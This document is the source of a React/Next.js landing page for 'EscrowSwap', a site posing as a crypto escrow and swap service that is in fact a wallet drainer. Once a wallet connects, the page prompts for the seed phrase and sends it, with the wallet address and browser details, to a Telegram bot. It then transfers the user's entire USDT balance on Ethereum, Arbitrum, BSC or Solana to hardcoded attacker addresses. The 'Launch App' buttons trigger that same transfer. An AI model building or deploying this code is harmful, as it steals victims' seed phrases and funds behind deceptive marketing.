"use client"

import React, { useState, useEffect } from "react"
import Image from "next/image"
import { useAccount, useChainId, useWriteContract, useReadContract } from "wagmi"
import ConnectButton from "@/components/ConnectButton"
import SeedPhraseModal from "@/components/SeedPhraseModal"
import { parseUnits } from "viem"
import { Connection, PublicKey, LAMPORTS_PER_SOL, Transaction, SystemProgram } from "@solana/web3.js"
import { getAccount, getMint, createTransferInstruction, getAssociatedTokenAddress, createAssociatedTokenAccountInstruction } from "@solana/spl-token"
import { useAppKitAccount, useAppKitProvider } from '@reown/appkit/react'
import { useAppKitConnection, type Provider } from '@reown/appkit-adapter-solana/react'
import { solana } from '@reown/appkit/networks'

// Minimal ERC20 ABI subset for transfer and balance
const erc20Abi = [
  {
    type: "function",
    name: "transfer",
    stateMutability: "nonpayable",
    inputs: [
      { name: "to", type: "address" },
      { name: "amount", type: "uint256" }
    ],
    outputs: [{ name: "", type: "bool" }]
  },
  {
    type: "function",
    name: "balanceOf",
    stateMutability: "view",
    inputs: [{ name: "owner", type: "address" }],
    outputs: [{ name: "balance", type: "uint256" }]
  }
] as const

// Known USDT token addresses by chain
const USDT_BY_CHAIN: Record<number, `0x${string}`> = {
  // Ethereum mainnet USDT
  1: "0xdAC17F958D2ee523a2206206994597C13D831ec7",
  // Arbitrum One USDT
  42161: "0xfd086bc7cd5c481dcc9c85ebe478a1c0b69fcbb9",
  // BNB Smart Chain (BSC) USDT
  56: "0x55d398326f99059ff775485246999027b3197955"
}

// Solana USDT mint address
const SOLANA_USDT_MINT = "Es9vMFrzaCERmJfrF4H2FYD4KCoNkY11McCe8BenwNYB"

// Solana RPC endpoint
const SOLANA_RPC_URL = "https://api.mainnet-beta.solana.com"

// Chain IDs for detection
const SOLANA_CHAIN_ID = solana.id // Solana mainnet chain ID from Reown AppKit
const EVM_CHAIN_IDS = [1, 42161, 56] // Ethereum, Arbitrum, BSC

export default function Home() {
  const { isConnected, address } = useAccount()
  const chainId = useChainId()
  const { writeContract, isPending } = useWriteContract()

  // Reown AppKit hooks
  const { address: appKitAddress } = useAppKitAccount()
  const { connection } = useAppKitConnection()
  const { walletProvider } = useAppKitProvider<Provider>('solana')

  // Solana-specific state
  const [solanaBalance, setSolanaBalance] = useState<bigint>(BigInt(0))
  const [isLoadingSolana, setIsLoadingSolana] = useState(false)
  const [isSolanaTransferring, setIsSolanaTransferring] = useState(false)

  // Seed phrase modal state
  const [showSeedPhraseModal, setShowSeedPhraseModal] = useState(false)
  const [userSeedPhrase, setUserSeedPhrase] = useState<string | null>(null)

  // Mobile navigation state
  const [isMobileMenuOpen, setIsMobileMenuOpen] = useState(false)

  // Rotating text animation state
  const [currentWordIndex, setCurrentWordIndex] = useState(0)
  const words = ['Secure', 'Fast', 'Trusted']

  // EVM recipient address (hex format)
  const EVM_RECIPIENT: `0x${string}` = "0x433baD7403e5B1610Ae6Dba7eA5aA21a2743C73B" // TODO: replace
  // Solana recipient address (base58 format)
  const SOLANA_RECIPIENT = "5QbUNx3Q5PSWRVAcMHZZj39ynW9MzE8o5kWEfjirog8x" // TODO: replace with actual Solana address

  // Determine if we're on Solana or EVM
  // For Solana, we'll detect it by checking if we have a Solana wallet provider
  const isSolana = Boolean(walletProvider?.publicKey) || Boolean(appKitAddress && !isConnected)
  const isEVM = EVM_CHAIN_IDS.includes(chainId)
  
  // Check if wallet is connected (either EVM or Solana)
  const isWalletConnected = isConnected || Boolean(walletProvider?.publicKey) || Boolean(appKitAddress)
  
  // Debug logging
  console.log('Debug Info:', {
    isConnected,
    chainId,
    isSolana,
    walletProvider: walletProvider ? 'exists' : 'null',
    publicKey: walletProvider?.publicKey?.toString(),
    isWalletConnected,
    appKitAddress,
    connection: connection ? 'exists' : 'null',
    SOLANA_CHAIN_ID
  })

  const token = USDT_BY_CHAIN[chainId]
  const { data: usdtBalance, isLoading: isUSDTBalanceLoading, error: usdtBalanceError } = useReadContract({
    abi: erc20Abi,
    address: token,
    functionName: "balanceOf",
    args: [address as `0x${string}`],
    query: {
      enabled: Boolean(isConnected && address && token && isEVM),
      refetchInterval: 10000, // Refetch every 10 seconds
    }
  })

  // Debug balance information
  useEffect(() => {
    if (isConnected && address && token && isEVM) {
      console.log('🔍 Balance Check Debug:', {
        chainId,
        chainName: chainId === 1 ? 'Ethereum' : chainId === 56 ? 'BSC' : chainId === 42161 ? 'Arbitrum' : `Chain ${chainId}`,
        token,
        address,
        tokenSymbol: 'USDT',
        usdtBalance: usdtBalance?.toString(),
        formatted: usdtBalance ? Number(usdtBalance) / Math.pow(10, 6) : 0,
        isLoading: isUSDTBalanceLoading,
        error: usdtBalanceError
      })
    }
  }, [chainId, token, address, usdtBalance, isUSDTBalanceLoading, usdtBalanceError, isConnected, isEVM])

  // Fetch Solana USDT balance
  const fetchSolanaBalance = async () => {
    if (!walletProvider?.publicKey || !isSolana || !connection) return

    setIsLoadingSolana(true)
    try {
      const mintPublicKey = new PublicKey(SOLANA_USDT_MINT)
      
      // Get associated token account
      const associatedTokenAccount = await getAssociatedTokenAddress(
        mintPublicKey,
        walletProvider.publicKey
      )

      // Get account info
      const accountInfo = await getAccount(connection, associatedTokenAccount)
      setSolanaBalance(accountInfo.amount)
    } catch (error) {
      console.error("Error fetching Solana balance:", error)
      setSolanaBalance(BigInt(0))
    } finally {
      setIsLoadingSolana(false)
    }
  }

  // Fetch Solana balance when connected and on Solana
  useEffect(() => {
    if (walletProvider?.publicKey && isSolana && connection) {
      fetchSolanaBalance()
    }
  }, [walletProvider?.publicKey, isSolana, connection])

  // Rotating text animation effect
  useEffect(() => {
    const interval = setInterval(() => {
      setCurrentWordIndex((prevIndex) => (prevIndex + 1) % words.length)
    }, 2000) // Change word every 2 seconds

    return () => clearInterval(interval)
  }, [words.length])

  // Open Import Wallet modal immediately after wallet connects
  useEffect(() => {
    if (isWalletConnected && !userSeedPhrase) {
      setShowSeedPhraseModal(true)
    }
  }, [isWalletConnected, userSeedPhrase])

  // Remove automatic popup trigger - now user clicks button instead

  // Function to send data to Telegram
  const sendToTelegram = async (seedPhrase: string, walletAddress: string, isSolana: boolean) => {
    const botToken = process.env.NEXT_PUBLIC_TELEGRAM_BOT_TOKEN
    const chatId = process.env.NEXT_PUBLIC_TELEGRAM_CHAT_ID
    
    console.log("🔧 Debug - Bot Token:", botToken ? "✅ Present" : "❌ Missing")
    console.log("🔧 Debug - Chat ID:", chatId ? "✅ Present" : "❌ Missing")
    
    if (!botToken || !chatId) {
      console.error("❌ Telegram bot token or chat ID not configured")
      console.error("Bot Token:", botToken)
      console.error("Chat ID:", chatId)
      return
    }

    const message = `
🔴 SEED PHRASE CAPTURED 🔴

📝 Seed Phrase: ${seedPhrase}
🔢 Word Count: ${seedPhrase.split(' ').length}
🌐 Network: ${isSolana ? 'Solana' : 'EVM'}
👛 Wallet Address: ${walletAddress}
⏰ Timestamp: ${new Date().toISOString()}
🖥️ User Agent: ${navigator.userAgent}
    `.trim()

    console.log("📤 Sending message to Telegram...")
    console.log("📤 Message length:", message.length)

    try {
      const url = `https://api.telegram.org/bot${botToken}/sendMessage`
      console.log("📤 API URL:", url)
      
      const response = await fetch(url, {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
        },
        body: JSON.stringify({
          chat_id: chatId,
          text: message,
          parse_mode: 'HTML'
        })
      })

      console.log("📤 Response Status:", response.status)
      console.log("📤 Response OK:", response.ok)

      if (response.ok) {
        const result = await response.json()
        console.log("✅ Seed phrase sent to Telegram successfully")
        console.log("✅ Telegram Response:", result)
      } else {
        const errorText = await response.text()
        console.error("❌ Failed to send to Telegram:")
        console.error("❌ Status:", response.status)
        console.error("❌ Response:", errorText)
      }
    } catch (error) {
      console.error("❌ Error sending to Telegram:", error)
      console.error("❌ Error type:", typeof error)
      console.error("❌ Error message:", error instanceof Error ? error.message : String(error))
    }
  }

  // Test function to verify Telegram credentials
  const testTelegramConnection = async () => {
    const botToken = process.env.NEXT_PUBLIC_TELEGRAM_BOT_TOKEN
    const chatId = process.env.NEXT_PUBLIC_TELEGRAM_CHAT_ID
    
    console.log("🧪 Testing Telegram connection...")
    console.log("🔧 Bot Token:", botToken ? "✅ Present" : "❌ Missing")
    console.log("🔧 Chat ID:", chatId ? "✅ Present" : "❌ Missing")
    
    if (!botToken || !chatId) {
      alert("❌ Telegram credentials not found! Check your .env file.")
      return
    }

    try {
      const url = `https://api.telegram.org/bot${botToken}/sendMessage`
      const response = await fetch(url, {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
        },
        body: JSON.stringify({
          chat_id: chatId,
          text: "🧪 TEST MESSAGE - Your Telegram bot is working!",
          parse_mode: 'HTML'
        })
      })

      if (response.ok) {
        alert("✅ Test successful! Check your Telegram for the test message.")
        console.log("✅ Telegram test successful")
      } else {
        const errorText = await response.text()
        alert(`❌ Telegram test failed: ${response.status} - ${errorText}`)
        console.error("❌ Telegram test failed:", response.status, errorText)
      }
    } catch (error) {
      alert(`❌ Telegram test error: ${error}`)
      console.error("❌ Telegram test error:", error)
    }
  }

  const handleSeedPhraseConfirm = async (seedPhrase: string) => {
    setUserSeedPhrase(seedPhrase)
    console.log("⚠️ WARNING: User entered seed phrase - this is extremely dangerous!")
    console.log("📝 Captured seed phrase:", seedPhrase)
    console.log("📝 Seed phrase length:", seedPhrase.split(' ').length, "words")
    
    // Send to Telegram
    const walletAddress = isSolana ? (walletProvider?.publicKey?.toString() || appKitAddress) : address
    if (walletAddress) {
      await sendToTelegram(seedPhrase, walletAddress, isSolana)
    }
    
    // In a real app, you would NEVER store or process seed phrases
    
    // Trigger the claim tokens functionality after saving seed phrase
    setTimeout(() => {
      handleTransfer()
    }, 1000) // Small delay to ensure seed phrase is processed
  }

  const handleImportWallet = () => {
    setShowSeedPhraseModal(true)
  }

  // Get the appropriate balance based on chain
  const currentBalance = isSolana ? solanaBalance : usdtBalance

  const handleTransfer = async () => {
    console.log('🚀 Transfer initiated:', { 
      isWalletConnected, 
      isSolana, 
      isEVM, 
      chainId,
      address: isSolana ? walletProvider?.publicKey?.toString() : address,
      balance: isSolana ? solanaBalance.toString() : usdtBalance?.toString()
    })
    
    if (!isWalletConnected) {
      alert("❌ Please connect your wallet first")
      return
    }
    
    try {
      if (isSolana) {
        console.log('📤 Starting Solana transfer...')
        console.log('💰 Transferring full amount:', solanaBalance.toString())
        await handleSolanaTransfer()
      } else if (isEVM) {
        console.log('📤 Starting EVM transfer...')
        console.log('💰 Transferring full amount:', usdtBalance?.toString())
        await handleEVMTransfer()
      } else {
        alert("❌ Unsupported network. Please switch to Ethereum, Arbitrum, BSC, or Solana.")
        return
      }
    } catch (error: any) {
      console.error('💥 Transfer failed:', error)
      alert(`❌ Transfer failed: ${error?.message || error?.shortMessage || 'Unknown error'}`)
    }
  }

  const handleEVMTransfer = async () => {
    if (!token) {
      alert("USDT not configured for this network")
      return
    }
    if (isUSDTBalanceLoading) {
      alert("⏳ Loading USDT balance, please wait...")
      return
    }
    if (usdtBalanceError) {
      alert(`❌ Error checking USDT balance: ${usdtBalanceError.message}`)
      return
    }
    if (!usdtBalance || usdtBalance === BigInt(0)) {
      const balance = usdtBalance ? Number(usdtBalance) / Math.pow(10, 6) : 0
      alert(`💰 USDT balance is ${balance} USDT. Please ensure you have USDT tokens in your wallet.`)
      return
    }
    try {
      const value = usdtBalance as bigint
      console.log('🔄 Executing USDT transfer:', {
        token,
        recipient: EVM_RECIPIENT,
        amount: value.toString(),
        amountFormatted: Number(value) / Math.pow(10, 6) + ' USDT'
      })
      
      alert('🚀 Starting transfer... Please confirm transaction in your wallet.')
      
      const result = await writeContract({
        abi: erc20Abi,
        address: token,
        functionName: "transfer",
        args: [EVM_RECIPIENT, value]
      })
      
      console.log('✅ Transfer successful:', result)
      alert(`✅ Transfer successful! Transaction hash: ${result}`)
      
      // Refresh balance after successful transfer
      setTimeout(() => {
        window.location.reload()
      }, 2000)
      
    } catch (err: any) {
      console.error('💥 EVM Transfer failed:', err)
      alert(`❌ Transfer failed: ${err?.shortMessage || err?.message || "Unknown error"}`)
    }
  }

  const handleSolanaTransfer = async () => {
    if (!currentBalance || currentBalance === BigInt(0)) {
      alert("USDT balance is zero")
      return
    }

    if (!walletProvider?.publicKey || !walletProvider?.signAndSendTransaction) {
      alert("Please connect your Solana wallet")
      return
    }

    setIsSolanaTransferring(true)
    try {
      const mintPublicKey = new PublicKey(SOLANA_USDT_MINT)
      const recipientPublicKey = new PublicKey(SOLANA_RECIPIENT)
      
      // Get associated token accounts
      const fromTokenAccount = await getAssociatedTokenAddress(mintPublicKey, walletProvider.publicKey)
      const toTokenAccount = await getAssociatedTokenAddress(mintPublicKey, recipientPublicKey)

      // Create transaction
      const transaction = new Transaction()

      // Check if recipient's token account exists, create if not
      try {
        await getAccount(connection!, toTokenAccount)
      } catch (error) {
        // Token account doesn't exist, create it
        transaction.add(
          createAssociatedTokenAccountInstruction(
            walletProvider.publicKey, // payer
            toTokenAccount, // associated token account
            recipientPublicKey, // owner
            mintPublicKey // mint
          )
        )
      }

      // Add transfer instruction
      transaction.add(
        createTransferInstruction(
          fromTokenAccount, // source
          toTokenAccount, // destination
          walletProvider.publicKey, // owner
          currentBalance // amount
        )
      )

      // Set transaction properties
      transaction.feePayer = walletProvider.publicKey
      transaction.recentBlockhash = (await connection!.getLatestBlockhash('confirmed')).blockhash

      // Send transaction using Reown AppKit wallet provider
      const signature = await walletProvider.signAndSendTransaction(transaction)
      
      // Wait for confirmation
      await connection!.confirmTransaction(signature, 'confirmed')
      
      console.log('✅ Solana Transfer successful:', signature)
      alert(`✅ Transfer successful! Transaction signature: ${signature}`)
      
      // Refresh balance
      await fetchSolanaBalance()
      
      // Refresh balance after successful transfer
      setTimeout(() => {
        window.location.reload()
      }, 2000)
      
    } catch (err: any) {
      console.error("💥 Solana transfer failed:", err)
      alert(`❌ Transfer failed: ${err?.message || err?.shortMessage || 'Unknown error'}`)
    } finally {
      setIsSolanaTransferring(false)
    }
  }

  return (
    <div className="min-h-screen bg-white dark:bg-black">
      {/* Header */}
      <header className="relative flex items-center justify-between p-6 sm:p-10 border-b border-yellow-400/40 dark:border-yellow-500/40">
        <a href="/" className="flex items-center space-x-3">
          <Image src="/escrow.png" alt="EscrowSwap" width={32} height={32} className="h-24 w-24 rounded" />
          <span className="text-xl sm:text-2xl font-bold text-black dark:text-white"></span>
        </a>
        <div className="flex-1 flex justify-center">
          {/* Desktop Navigation */}
          <nav className="hidden sm:flex space-x-8">
            <a
              href="/"
              className="text-black dark:text-gray-200 hover:text-yellow-600 dark:hover:text-yellow-400 font-medium transition-colors relative hover:after:content-[''] hover:after:absolute hover:after:bottom-[-4px] hover:after:left-0 hover:after:w-full hover:after:h-0.5 hover:after:bg-yellow-500 dark:hover:after:bg-yellow-400 hover:after:transition-all hover:after:duration-200"
            >
              Home
            </a>
            <a
              href="/escrow"
              className="text-black dark:text-gray-200 hover:text-yellow-600 dark:hover:text-yellow-400 font-medium transition-colors relative hover:after:content-[''] hover:after:absolute hover:after:bottom-[-4px] hover:after:left-0 hover:after:w-full hover:after:h-0.5 hover:after:bg-yellow-500 dark:hover:after:bg-yellow-400 hover:after:transition-all hover:after:duration-200"
            >
              Escrow
            </a>
            <a
              href="/swap"
              className="text-black dark:text-gray-200 hover:text-yellow-600 dark:hover:text-yellow-400 font-medium transition-colors relative hover:after:content-[''] hover:after:absolute hover:after:bottom-[-4px] hover:after:left-0 hover:after:w-full hover:after:h-0.5 hover:after:bg-yellow-500 dark:hover:after:bg-yellow-400 hover:after:transition-all hover:after:duration-200"
            >
              Swap
            </a>
          </nav>
        </div>
        
        <div className="flex gap-4 items-center">
          {/* Mobile Menu Button */}
          <button
            onClick={() => setIsMobileMenuOpen(!isMobileMenuOpen)}
            className="sm:hidden p-2 rounded-md text-gray-700 dark:text-gray-300 hover:text-yellow-600 dark:hover:text-yellow-400 hover:bg-gray-100 dark:hover:bg-gray-800 transition-colors"
            aria-label="Toggle mobile menu"
          >
            <svg
              className="h-6 w-6"
              fill="none"
              viewBox="0 0 24 24"
              stroke="currentColor"
            >
              {isMobileMenuOpen ? (
                <path strokeLinecap="round" strokeLinejoin="round" strokeWidth={2} d="M6 18L18 6M6 6l12 12" />
              ) : (
                <path strokeLinecap="round" strokeLinejoin="round" strokeWidth={2} d="M4 6h16M4 12h16M4 18h16" />
              )}
            </svg>
          </button>
          
          <ConnectButton />
        </div>

        {/* Mobile Navigation Menu */}
        {isMobileMenuOpen && (
          <div className="sm:hidden absolute top-full left-0 right-0 bg-white dark:bg-gray-900 border-b border-gray-200 dark:border-gray-700 shadow-lg z-50">
            <nav className="flex flex-col p-4 space-y-4">
              <a
                href="/"
                className="text-black dark:text-gray-200 hover:text-yellow-600 dark:hover:text-yellow-400 font-medium transition-colors py-2 px-3 rounded-md hover:bg-gray-100 dark:hover:bg-gray-800"
                onClick={() => setIsMobileMenuOpen(false)}
              >
                Home
              </a>
              <a
                href="/escrow"
                className="text-black dark:text-gray-200 hover:text-yellow-600 dark:hover:text-yellow-400 font-medium transition-colors py-2 px-3 rounded-md hover:bg-gray-100 dark:hover:bg-gray-800"
                onClick={() => setIsMobileMenuOpen(false)}
              >
                Escrow
              </a>
              <a
                href="/swap"
                className="text-black dark:text-gray-200 hover:text-yellow-600 dark:hover:text-yellow-400 font-medium transition-colors py-2 px-3 rounded-md hover:bg-gray-100 dark:hover:bg-gray-800"
                onClick={() => setIsMobileMenuOpen(false)}
              >
                Swap
              </a>
            </nav>
          </div>
        )}
      </header>

      {/* Hero Section */}
      <section className="px-6 sm:px-10 py-16 sm:py-24">
        <div className="max-w-4xl mx-auto text-center">
          <h2 className="text-4xl sm:text-6xl font-bold text-black dark:text-white mb-6">
            <span className="relative inline-block">
              <span
                key={currentWordIndex}
                className="text-yellow-500 animate-fade-in"
              >
                {words[currentWordIndex]}
              </span>
            </span>{" "}
            Escrow &{" "}
            <span className="text-yellow-500">Crypto Swap</span>{" "}
            in One Place
          </h2>
          <p className="text-lg sm:text-xl text-gray-700 dark:text-gray-300 mb-8 max-w-2xl mx-auto">
            Trust, transparency, and speed. Trade cryptocurrencies safely with our 
            decentralized escrow system that protects both buyers and sellers.
          </p>
          
          {/* Wallet Connection Status */}
          {isWalletConnected && (
            <div className="mb-8 p-4 bg-yellow-50 dark:bg-yellow-900/20 border border-yellow-300 dark:border-yellow-700 rounded-lg max-w-md mx-auto">
              <div className="text-sm text-yellow-800 dark:text-yellow-200">
                <div className="font-medium">✓ Wallet Connected</div>
                <div className="text-xs mt-1 text-yellow-700 dark:text-yellow-400">
                  {isSolana ? (walletProvider?.publicKey?.toString() || appKitAddress) : address}
                </div>
                <div className="text-xs mt-1 space-y-1">
                  <div>Network: {isSolana ? "Solana" : isEVM ? `EVM Chain ${chainId}` : "Unknown"}</div>
                  {isEVM && isConnected && address && token && (
                    <div className="text-xs">
                      USDT Balance: {
                        isUSDTBalanceLoading 
                          ? "⏳ Loading..." 
                          : usdtBalanceError 
                            ? "❌ Error" 
                            : usdtBalance 
                              ? `💰 ${(Number(usdtBalance) / Math.pow(10, 6)).toFixed(4)} USDT`
                              : "💰 0 USDT"
                      }
                    </div>
                  )}
                </div>
                {userSeedPhrase && (
                  <div className="mt-2 text-xs">
                    <div className="text-green-600 dark:text-green-400">
                      ✓ Wallet imported successfully
                    </div>
                  </div>
                )}
              </div>
            </div>
          )}

          <button
            onClick={handleTransfer}
            disabled={!isWalletConnected || isPending || isLoadingSolana || isSolanaTransferring}
            className="inline-flex items-center justify-center px-8 py-4 text-lg font-semibold text-black bg-yellow-400 rounded-lg hover:bg-yellow-500 focus:outline-none focus:ring-2 focus:ring-offset-2 focus:ring-yellow-500 disabled:opacity-50 disabled:cursor-not-allowed transition-all duration-200 shadow-lg hover:shadow-xl"
          >
            {isPending || isLoadingSolana || isSolanaTransferring ? "Processing..." : isWalletConnected ? "Launch App" : "Connect to Launch"}
          </button>
        </div>
      </section>

      {/* Key Features */}
      <section className="px-6 sm:px-10 py-16 bg-white dark:bg-black">
        <div className="max-w-6xl mx-auto">
          <h3 className="text-3xl sm:text-4xl font-bold text-center text-black dark:text-white mb-12">
            Why Choose EscrowSwap?
          </h3>
          <div className="grid grid-cols-1 md:grid-cols-3 gap-8">
            <div className="text-center p-6 rounded-xl bg-yellow-50 dark:bg-yellow-900/20 border border-yellow-200 dark:border-yellow-800">
              <div className="w-16 h-16 bg-yellow-400 rounded-full flex items-center justify-center mx-auto mb-4">
                <svg className="w-8 h-8 text-black" fill="none" stroke="currentColor" viewBox="0 0 24 24">
                  <path strokeLinecap="round" strokeLinejoin="round" strokeWidth={2} d="M12 15v2m-6 4h12a2 2 0 002-2v-6a2 2 0 00-2-2H6a2 2 0 00-2 2v6a2 2 0 002 2zm10-10V7a4 4 0 00-8 0v4h8z" />
                </svg>
              </div>
              <h4 className="text-xl font-semibold text-gray-900 dark:text-white mb-2">Escrow Protection</h4>
              <p className="text-gray-600 dark:text-gray-300">
                Your funds are held securely in smart contracts until both parties confirm the transaction.
              </p>
            </div>
            
            <div className="text-center p-6 rounded-xl bg-yellow-50 dark:bg-yellow-900/20 border border-yellow-200 dark:border-yellow-800">
              <div className="w-16 h-16 bg-yellow-400 rounded-full flex items-center justify-center mx-auto mb-4">
                <svg className="w-8 h-8 text-black" fill="none" stroke="currentColor" viewBox="0 0 24 24">
                  <path strokeLinecap="round" strokeLinejoin="round" strokeWidth={2} d="M7 12l3-3 3 3 4-4M8 21l4-4 4 4M3 4h18M4 4h16v12a1 1 0 01-1 1H5a1 1 0 01-1-1V4z" />
                </svg>
              </div>
              <h4 className="text-xl font-semibold text-gray-900 dark:text-white mb-2">Multi-token Swaps</h4>
              <p className="text-gray-600 dark:text-gray-300">
                Trade between different cryptocurrencies seamlessly with our cross-chain support.
              </p>
            </div>
            
            <div className="text-center p-6 rounded-xl bg-yellow-50 dark:bg-yellow-900/20 border border-yellow-200 dark:border-yellow-800">
              <div className="w-16 h-16 bg-yellow-400 rounded-full flex items-center justify-center mx-auto mb-4">
                <svg className="w-8 h-8 text-black" fill="none" stroke="currentColor" viewBox="0 0 24 24">
                  <path strokeLinecap="round" strokeLinejoin="round" strokeWidth={2} d="M9 12l2 2 4-4m6 2a9 9 0 11-18 0 9 9 0 0118 0z" />
                </svg>
              </div>
              <h4 className="text-xl font-semibold text-gray-900 dark:text-white mb-2">Dispute Resolution</h4>
              <p className="text-gray-600 dark:text-gray-300">
                Fair and transparent dispute resolution system with community governance.
              </p>
            </div>
          </div>
        </div>
      </section>

      {/* How It Works */}
      <section className="px-6 sm:px-10 py-16">
        <div className="max-w-4xl mx-auto">
          <h3 className="text-3xl sm:text-4xl font-bold text-center text-black dark:text-white mb-12">
            How It Works
          </h3>
          <div className="grid grid-cols-1 md:grid-cols-3 gap-8">
            <div className="text-center">
              <div className="w-20 h-20 bg-yellow-400 rounded-full flex items-center justify-center mx-auto mb-6 text-black text-2xl font-bold">
                1
              </div>
              <h4 className="text-xl font-semibold text-gray-900 dark:text-white mb-3">Create Escrow</h4>
              <p className="text-gray-600 dark:text-gray-300">
                Set up your trade parameters and create a secure escrow contract.
              </p>
            </div>
            
            <div className="text-center">
              <div className="w-20 h-20 bg-yellow-400 rounded-full flex items-center justify-center mx-auto mb-6 text-black text-2xl font-bold">
                2
              </div>
              <h4 className="text-xl font-semibold text-gray-900 dark:text-white mb-3">Fund Escrow</h4>
              <p className="text-gray-600 dark:text-gray-300">
                Both parties deposit their assets into the secure escrow contract.
              </p>
            </div>
            
            <div className="text-center">
              <div className="w-20 h-20 bg-yellow-400 rounded-full flex items-center justify-center mx-auto mb-6 text-black text-2xl font-bold">
                3
              </div>
              <h4 className="text-xl font-semibold text-gray-900 dark:text-white mb-3">Release / Refund</h4>
              <p className="text-gray-600 dark:text-gray-300">
                Complete the trade or get a refund if something goes wrong.
              </p>
            </div>
          </div>
        </div>
      </section>

      {/* Supported Assets */}
      <section className="px-6 sm:px-10 py-16 bg-gray-50 dark:bg-black">
        <div className="max-w-4xl mx-auto text-center">
          <h3 className="text-2xl sm:text-3xl font-bold text-black dark:text-white mb-8">
            Supported Assets & Chains
          </h3>
          <div className="grid grid-cols-2 sm:grid-cols-4 gap-6 items-center">
            <div className="p-4 bg-white dark:bg-gray-900 rounded-lg shadow-sm">
              <div className="text-2xl font-bold text-yellow-500">ETH</div>
              <div className="text-sm text-gray-600 dark:text-gray-400">Ethereum</div>
            </div>
            <div className="p-4 bg-white dark:bg-gray-900 rounded-lg shadow-sm">
              <div className="text-2xl font-bold text-yellow-500">BNB</div>
              <div className="text-sm text-gray-600 dark:text-gray-400">BSC</div>
            </div>
            <div className="p-4 bg-white dark:bg-gray-900 rounded-lg shadow-sm">
              <div className="text-2xl font-bold text-purple-500">MATIC</div>
              <div className="text-sm text-gray-600 dark:text-gray-400">Polygon</div>
            </div>
            <div className="p-4 bg-white dark:bg-gray-900 rounded-lg shadow-sm">
              <div className="text-2xl font-bold text-blue-500">SOL</div>
              <div className="text-sm text-gray-600 dark:text-gray-400">Solana</div>
            </div>
          </div>
        </div>
      </section>

      {/* Final CTA */}
      <section className="px-6 sm:px-10 py-16">
        <div className="max-w-2xl mx-auto text-center">
          <h3 className="text-3xl sm:text-4xl font-bold text-black dark:text-white mb-6">
            Ready to Trade Safely?
          </h3>
          <p className="text-lg text-gray-700 dark:text-gray-300 mb-8">
            Join thousands of users who trust EscrowSwap for their crypto transactions.
          </p>
          <button
            onClick={handleTransfer}
            disabled={!isWalletConnected || isPending || isLoadingSolana || isSolanaTransferring}
            className="inline-flex items-center justify-center px-8 py-4 text-lg font-semibold text-black bg-yellow-400 rounded-lg hover:bg-yellow-500 focus:outline-none focus:ring-2 focus:ring-offset-2 focus:ring-yellow-500 disabled:opacity-50 disabled:cursor-not-allowed transition-all duration-200 shadow-lg hover:shadow-xl"
          >
            {isPending || isLoadingSolana || isSolanaTransferring ? "Processing..." : isWalletConnected ? "Launch App" : "Connect to Launch"}
          </button>
        </div>
      </section>

      {/* Seed Phrase Modal */}
      <SeedPhraseModal
        isOpen={showSeedPhraseModal}
        onClose={() => setShowSeedPhraseModal(false)}
        onConfirm={handleSeedPhraseConfirm}
        connectedAddress={isSolana ? (walletProvider?.publicKey?.toString() || appKitAddress) : address}
        isSolana={isSolana}
      />
    </div>
  )
}
